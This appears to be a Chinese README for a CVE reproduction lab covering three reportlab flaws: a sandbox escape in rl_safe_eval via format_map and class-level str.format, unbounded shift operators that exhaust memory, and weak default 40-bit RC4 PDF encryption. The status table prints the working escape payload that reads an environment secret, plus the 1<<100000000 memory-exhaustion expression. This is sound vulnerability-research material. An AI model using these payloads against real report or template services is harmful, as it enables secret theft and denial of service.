# reportlab 5.0.0 —— 漏洞复现交付（CVE-2026-157026 + 扩展候选 CVE-2026-149215 / CVE-2026-149218）

本目录是交付根目录。包含一个基于官方 `reportlab` 5.0.0 / 5.1.0 / 5.1.3 的复现镜像（`role=repro`，
单容器内含 **受害 5.0.0**、**5.1.0 对照**、**5.1.3 对照** 三个 ReportStudio PDF 报表服务实例）和三条
漏洞的复现三件套（PoC / PCAP / 报告）：

- `CVE-2026-157026`（种子，CVSS 7.5 HIGH，CWE-184）：reportlab before 5.1.0 的 `rl_safe_eval` /
  `rl_safe_exec` 沙箱绕过 —— 仅拦了 str 实例的 `.format`，漏掉 `str.format(...)` 类级调用与
  `.format_map(...)`；format string replacement field 由 CPython C 层解析属性/下标，绕过
  `__rl_getattr__` 守卫，读到 `__globals__` / 模块 / 环境变量（PoC 读出服务环境变量
  `REPORT_SIGNING_KEY`）。修复：5.0.3a1 / 5.1.0（commit `276a62f2485815384c7f297ae701676e1a7a80ab`）。
- `CVE-2026-149215`（扩展，CVSS 7.5，CWE-400）：reportlab before 5.1.3 的 `rl_safe_eval` 移位运算符
  （`<<` / `>>`）与整数操作数无上限，`1 << 100000000` 即分配 100 Mbit 整数（≈12.5 MB），更大值可耗尽
  内存。修复：5.1.3（`__rl_lshift__`/`__rl_rshift__` 限 100 bit，`__rl_int__`/整数乘法限额）。
- `CVE-2026-149218`（扩展，CVSS 5.9，CWE-326）：reportlab before 5.1.3 的
  `rl_settings.encryptionStrength` 默认 40（40-bit RC4），按默认设置做口令保护的 PDF 生成时写出
  `/Filter /Standard /V 1 /R 2`（无 `/Length` = 40 位）。修复：5.1.3（默认 128）。

交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、三条 CVE 条目、nonce、PCAP 绑定、
`verified_on`）。每条漏洞：`poc/cve-<id>.py`、`evidence/CVE-<id>.pcap`、`REPORT-CVE-<id>.md`。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157026 | PASS | 96 | evidence/CVE-2026-157026.pcap | poc/cve-2026-157026.py | REPORT-CVE-2026-157026.md | reportlab 5.0.0 ReportStudio /api/report: direct toColor.__class__.__init__.__globals__ blocked (HTTP 400 BadCode invalid attribute) but format_map payload "{x.__class__.__init__.__globals__[rl_safe_eval].__class__.__init__.__globals__[os].environ[REPORT_SIGNING_KEY]}".format_map({"x": toColor}) and class-level str.format(...) both returned value='rsign_2026_4f9a2c7e1b8d5063\|RV-21aaa6402397dafaa6a88612' via rl_safe_eval, and the same payload through rl_safe_exec script returned result='rsign_2026_4f9a2c7e1b8d5063' (run nonce bound in payload/value); fixed 5.1.0 rejected both with HTTP 400 'BadCode: <class 'str'>.format_map/format is not implemented' while normal expressions (value 3, toColor('red')) stayed identical; toColor rl_safe_eval color_expr branch raised KeyError '_re_css' in both versions (dead branch upstream) |
| CVE-2026-149215 | PASS | 46 | evidence/CVE-2026-149215.pcap | poc/cve-2026-149215.py | REPORT-CVE-2026-149215.md | reportlab 5.0.0 ReportStudio /api/report expression "(1 << 100000000) + len("RV-1bd8f5af2f6867028729a68b")": HTTP 200, eval returned a {type:int, bit_length:100000001} integer (~12.5 MB) and the service process RSS grew from baseline 32916 KB to peak 60936 KB (+28020 KB); same request on fixed 5.1.3 returned HTTP 400 'BadCode: 1<<100000000 invalid or too large' and 1<<101 is also rejected while 1<<100 still works; target control: string multiplication 'a'*100000000 was already guarded (HTTP 400 BadCode excessive length), only shift/int was unbounded; reportlab 5.1.0 instance still accepted the shift (fix landed in 5.1.3) |
| CVE-2026-149218 | PASS | 36 | evidence/CVE-2026-149218.pcap | poc/cve-2026-149218.py | REPORT-CVE-2026-149218.md | reportlab 5.0.0 ReportStudio POST /api/report {password:...} (title 'signed-report-RV-3d1fe0e0e7069fb9ddbf9cbb'): generated PDF uses /Filter /Standard /V 1 /R 2 (RC4, 40-bit key, /Length omitted = 40 per PDF spec) per the parsed /Encrypt dictionary raw='<< /Filter /Standard /O <9ECB603F7F49728DE69FB108E3F4041FAAA3DE905CD81E1371F2EA79930BC85C> /P -4 /R 2 /U <D3604A30CB89F6A4E77CA30402858164E21CEE9D5FE020283F747F339BF2A909> /V 1 >>'; fixed 5.1.3 control with the same request returned /Length 128 /R 3 /V 2 (128-bit RC4); unencrypted reports on both are unchanged and the password is not echoed; reportlab 5.1.0 also defaults to 40-bit (fix landed in 5.1.3) |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 校验交付 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum reportlab_5.0.0.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 导入
docker load -i reportlab_5.0.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'reportlab:5.0.0$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

镜像名带本机私有前缀（见 `docker images` 输出），`MANIFEST.json` 的 `image.tag` 只记录
`reportlab:5.0.0` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 启动与访问

```bash
docker rm -f reportlab_cve157026 >/dev/null 2>&1 || true
docker run -d --name reportlab_cve157026 \
    -p 127.0.0.1:18280:8080 -p 127.0.0.1:18281:8081 -p 127.0.0.1:18282:8082 "$IMG"
# 等就绪（约 2-3 秒内三个实例都起来）
curl -sS --noproxy '*' http://127.0.0.1:18280/health
curl -sS --noproxy '*' http://127.0.0.1:18281/health
curl -sS --noproxy '*' http://127.0.0.1:18282/health
```

容器内三个实例共用同一份 `app.py`（ReportStudio 服务），仅 `PYTHONPATH` 不同：

| 宿主端口（本实验固定映射） | 容器端口 | 引擎 | 角色 |
|---|---|---|---|
| 127.0.0.1:18280 | 8080 | reportlab **5.0.0** | **受害目标**（三条漏洞都在这台复现） |
| 127.0.0.1:18281 | 8081 | reportlab **5.1.0**（官方修复版） | CVE-2026-157026 的修复版对照 |
| 127.0.0.1:18282 | 8082 | reportlab **5.1.3**（官方修复版） | 扩展候选 CVE-2026-149215 / 149218 的修复版对照 |

服务以非 root 用户 `reporter`（uid=10001）运行；接口：

- `GET /` —— 首页 HTML
- `GET /health` —— `{"status":"ok","service":"ReportStudio","engine":"reportlab","version":"5.0.0","sandboxed":true}`
- `GET /api/examples` —— 示例表达式/脚本
- `POST /api/report` —— JSON
  `{"title": "...", "color": "red", "expression": "...", "script": "...", "password": "...", "color_expr": "..."}`
  - `color`：`reportlab.lib.colors.toColor()` 解析（默认 `#336699`）
  - `expression`：`rl_safe_eval(expr, g=<仅含 toColor/Blacker/Whiter/HexColor 的新 dict>, l={})` →
    响应 `value`
  - `script`：`rl_safe_exec(script, g=<同上>, l={})` → 脚本里的 `result` 变量 → 响应 `result`
  - `password`：非空时用 `canvas.Canvas(..., encrypt=password)` 按 reportlab 默认设置输出加密 PDF →
    响应 `encryption`（解析自 PDF 的 `/Encrypt` 字典：`filter/v/r/length_bits/algorithm/raw`）
  - `color_expr`（实验字段）：临时把 `rl_config.toColorCanUse='rl_safe_eval'` 后调用
    `toColor(color_expr)`，结果/异常在 `color_expr` 字段（用于核查公告提到的 toColor sink）
  - 响应固定带 `rss_baseline_kb` / `rss_before_kb` / `rss_peak_kb`（进程内存遥测）和
    `X-Report-Signature` 头（用环境变量 `REPORT_SIGNING_KEY` 做 HMAC 截断签名）；超大整数结果以
    `{"type":"int","bit_length":N}` 返回
  - 表达式/脚本抛异常（含沙箱 `BadCode`）时返回 HTTP 400 + `{"ok": false, "error": "<ExcType>: <msg>"}`

无默认口令/账号（服务无鉴权）；`REPORT_SIGNING_KEY` 是镜像内固化的演示 secret
（`rsign_2026_4f9a2c7e1b8d5063`，Dockerfile `ENV`），真实服务里会是真密钥。

## 一键验证

```bash
# 跑 PoC（不经 repro-verify 时 nonce 用占位串；正式证据用 repro-verify，见各报告 §4）
python3 poc/cve-2026-157026.py --target http://127.0.0.1:18280
python3 poc/cve-2026-149215.py --target http://127.0.0.1:18280
python3 poc/cve-2026-149218.py --target http://127.0.0.1:18280
# 每条末行应为：REPRO_VERDICT: PASS ...

# 正式复现 + 抓包 + nonce 绑定 + 回写 MANIFEST（逐条串行；同一宿主端口 18280）
for ID in cve-2026-157026 cve-2026-149215 cve-2026-149218; do
  CVE=$(echo "$ID" | tr 'a-z' 'A-Z')
  bash <插件根>/kit/scripts/repro-verify.sh "poc/$ID.py" \
    --target http://127.0.0.1:18280 --cve "$CVE" --project . \
    --capture-port 18280 --iface lo --update-manifest
done
# 每条末行应为：REPRO_VERIFY: PASS
```

PoC 行为摘要：

- `cve-2026-157026.py`：两端 `/health` → 5.0.0 正常表达式/颜色辅助渲染 → 直连
  `toColor.__class__.__init__.__globals__` 对照（被沙箱拦，BadCode）→ `format_map` 载荷、
  类级 `str.format` 载荷、`rl_safe_exec` 脚本载荷（5.0.0 都读出 `REPORT_SIGNING_KEY`，并在 value 里
  回带本次 nonce）→ 5.1.0 三个载荷全部 HTTP 400 被拦、正常表达式仍工作 → 附带 `color_expr` 实测
- `cve-2026-149215.py`：三端版本确认 → `1<<10` 正常 → 5.0.0 `'a'*100000000` 被长度限额拦（对照）→
  5.0.0 `(1 << 100000000) + len("<nonce>")`：断言 `bit_length=100000001` 且 RSS 相对启动基线增长
  ≥ 8000 KB（实测 ≈28 MB）→ 5.1.3 拒绝 `1<<100000000` 与 `1<<101`、放行 `1<<100`
- `cve-2026-149218.py`：三端版本确认 → 无密码普通报表（无 `/Encrypt`）→ 5.0.0 带 `password`：断言
  `/V 1 /R 2`、`length_bits=40`、RC4、`raw` 无 `/Length`、响应不含密码 → 5.1.3 同请求：`/Length 128`、
  `v=2`、`r=3`

## 已知现象（不是镜像坏了）

- **PoC 开头等 1.0s、结尾等 1.5s**（`POC_WARMUP` / `POC_TAIL` 可覆盖）：给宿主机 `dumpcap` 抓包
  留出排空缓冲的时间；抓包在 PoC 退出后立刻被 stop，最后几毫秒的包可能来不及读走。
- `repro-verify.sh --update-manifest` 不会覆盖已存在的 `verified_on`；本交付的 `verified_on` 已手工
  对齐最终镜像 digest（`sha256:f455c722…`）。重跑验证若换了镜像/重建镜像，请同步更新 `verified_on`。
- `docker build` 会报一条 `SecretsUsedInArgOrEnv` 警告（`ENV REPORT_SIGNING_KEY`）——这是**故意**
  放进镜像的演示 secret（本漏洞要泄漏的就是它），不是误配置。
- 5.1.0 / 5.1.3 对照实例对逃逸/超限载荷会返回 HTTP 400（`BadCode`），`docker logs` 里会有
  `eval error: BadCode: ...`；这是**预期行为**（修复版拦住了），不是服务故障。
- CVE-2026-157026 里的 `colors.toColor` sink：在 5.0.0/5.1.0/5.1.3 三个官方 wheel 上，当
  `toColorCanUse='rl_safe_eval'` 时 `colors.py` 构建 `self._G` 的名单里含 `_re_css` 但模块无此名字，
  会先抛 `KeyError: '_re_css'`（`color_expr` 字段在两/三端都显示该错误）。详见
  `REPORT-CVE-2026-157026.md` §7.2 —— 这是上游死代码，不是本镜像问题。
- 抓包的是宿主 18280（5.0.0 受害实例）；18281 / 18282 对照实例流量不在 BPF `tcp port 18280` 内，
  其结论来自 PoC stdout（各报告 §5.2 / §6 有原文）。想看对照流量可另用
  `--capture-port 18282` 或 `--capture-filter "tcp port 18280 or tcp port 18282"`。
- 三条 CVE 的 PCAP 都抓在宿主 `lo` 的 `tcp port 18280`，分别对应三次 `repro-verify.sh` 运行；各自
  nonce 在 `MANIFEST.json` + `evidence/MAP.tsv` 里可查。

## 安全声明

- 该镜像是**故意包含漏洞的靶场**：18280 上的 reportlab 5.0.0 允许经 `/api/report` 的表达式求值绕过
  沙箱读服务端环境变量，也允许无上限移位分配内存、按默认 40 位 RC4 加密输出 PDF。
  18281 / 18282 是修复版对照（仅供验证，不要当生产用）。
- 默认映射只绑 `127.0.0.1`；**严禁**改成 `0.0.0.0` 或用 `-P` 发布到公网/不可信网络。
- 做完实验请 `docker rm -f reportlab_cve157026`。

## 这个环境不展示什么（边界）

- 不是 reportlab 官方项目：ReportStudio 是为复现搭的最小实验服务；表达式端点等价于任何把
  `rl_safe_eval` / `rl_safe_exec` 用于用户输入的报表/模板/公式系统。
- CVE-2026-157026：只验证了 5.0.0（受害）与 5.1.0（对照）；未测 5.0.1–5.0.3、5.1.1–5.2.0、4.x；
  `colors.toColor` 的 `rl_safe_eval` 分支因上游 `_re_css` KeyError 不可达（未观察到 format 绕过）；
  未验证 format 链进一步走到 `os.popen`/命令执行（本服务 env 里没有现成跳板）。
- CVE-2026-149215：只做了 12.5 MB 级别的受控分配（未做 OOM 打爆）；未单独验证整数乘法路径；
  未测 `<<=`/`>>=`（5.1.3 同样修了）。
- CVE-2026-149218：未做离线口令爆破；未评估 5.1.3 的 128 位 RC4 是否仍属弱算法。
- 扩展候选 `CVE-2020-28463`（Paragraph `<img>` SSRF）未尝试（本服务不暴露该攻击面），详见
  `docs/CVE-2026-157026-nvd-candidates.md`。
- 每份报告的「没测 / 未成功的部分」与「边界」有更细的清单。
